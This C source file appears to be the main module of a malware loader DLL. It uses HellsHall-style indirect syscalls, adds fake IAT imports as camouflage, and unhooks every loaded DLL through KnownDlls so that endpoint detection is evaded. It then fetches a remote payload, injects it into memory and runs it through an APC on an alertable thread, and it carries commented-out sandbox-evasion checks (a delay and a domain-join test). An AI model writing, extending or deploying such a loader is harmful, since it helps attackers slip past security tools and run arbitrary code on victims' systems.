#include "..\Include\structs.h"
#include "..\Include\Helper.h"
#include "..\Include/HellsHall.h"

#ifdef _DEBUG
#include <stdio.h>
#endif


NTAPI_FUNC g_Nt = { 0  };
FLOAT fDelayTime = 0.3;  // Delay execution for 0.3 minute


extern __declspec(dllexport) int Start(){

    HANDLE		hProcess	= (HANDLE)-1,	// local process
				hThread		= NULL;
	PBYTE pFetchedPayload = NULL;
	DWORD dwSize = 0;
	ULONG_PTR uParameter = 0; //optional parameter
	PBYTE pInjectedPayload	= NULL;
	//converting to SIZE_T because syscall does not let DWORD or typecast in it for some reason
	SIZE_T		sSize		= NULL;


#ifdef _DEBUG
	//PrintHashes(); //used to debug hash matching
#endif
// 	if (!IsDomainJoined()) {
// #ifdef _DEBUG
// 		////printf("Domain not joined\n");
// #endif
// 		return 0;
// 	}
#ifdef _DEBUG

	//printf("[#] Press <Enter> To Start The Program ... ");
	//getchar();

#endif

	// Add fake imports to the IAT
	IatCamouflage();

	// initializing the used syscalls
	if (!InitializeNtSyscalls(&g_Nt)) {
#ifdef _DEBUG
		//printf("[!] Failed To Initialize The Specified Indirect-Syscalls \n");
#endif
		return -1;
	}
#ifdef _DEBUG
	//printf("Delaying for %f seconds", fDelayTime* 60);
#endif
#ifndef _DEBUG
	//DelayExecution(fDelayTime, &g_Nt);
#endif
#ifdef _DEBUG
	//printf("[+] Delay complete, unhooking Dlls.\n");
#endif
	if (!UnhookAllDllsViaKnownDllsDir(&g_Nt)) {
#ifdef _DEBUG
		//printf("[!] Failed To Unhook All Dlls \n");
#endif
		return -1;
	}
#ifdef _DEBUG
	//printf("\t[+] Dlls unhooked.\n");
	//printf("[+]Fetching payload...\n");
#endif
	if (!FetchPayload(&pFetchedPayload, &sSize)) {
#ifdef _DEBUG
		//printf("[!] Failed to fetch payload\n");
#endif
		return -1;
	}
#ifdef _DEBUG
	//printf("Payload loaded %llu bytes at address:0x%p\n", sSize,pFetchedPayload);
#endif

#ifdef _DEBUG
	//printf("[#] Press <Enter> To Inject Payload ... ");
	//getchar();
#endif

	if (!InjectPayload(pFetchedPayload, sSize, &pInjectedPayload)) {
#ifdef _DEBUG
		//printf("[!] Failed To InjectPayload \n");
#endif
		return -1;
	}
#ifdef _DEBUG
	//printf("[#] Press <Enter> To Execute The Payload ... ");
	//getchar();

	//printf("Running...\n\n");
#endif

	//Payload Execution - Creates Alertable Thread and runs APC
	if (!Run(hThread, hProcess, &pInjectedPayload, uParameter, TRUE)) {
		return -1;
	}
#ifdef _DEBUG
	//printf("[#] Press <Enter> To Quit ... ");
	//getchar();
#endif

}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {

    switch (dwReason) {

        case DLL_PROCESS_ATTACH: {
            MessageBoxA(NULL, "Hello World!", "Hello World!", MB_OK);
            break;
        }

        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DETACH:
            break;
    }

    return TRUE;
}
